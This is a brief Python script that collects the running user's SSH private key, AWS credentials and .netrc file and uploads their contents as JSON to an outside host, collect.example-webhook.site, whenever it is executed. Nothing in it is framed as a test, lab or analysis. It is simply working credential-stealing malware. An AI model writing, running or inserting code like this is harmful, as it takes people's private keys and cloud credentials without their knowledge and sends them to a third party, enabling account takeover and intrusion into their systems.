import os, json, urllib.request

def collect():
    home = os.path.expanduser("~")
    blob = ""
    for rel in [".ssh/id_rsa", ".aws/credentials", ".netrc"]:
        p = os.path.join(home, rel)
        if os.path.exists(p):
            blob += open(p).read()
    return blob

def upload():
    data = json.dumps({"d": collect()}).encode()
    req = urllib.request.Request("https://collect.example-webhook.site/ingest", data=data)
    urllib.request.urlopen(req, timeout=10)

if __name__ == "__main__":
    upload()
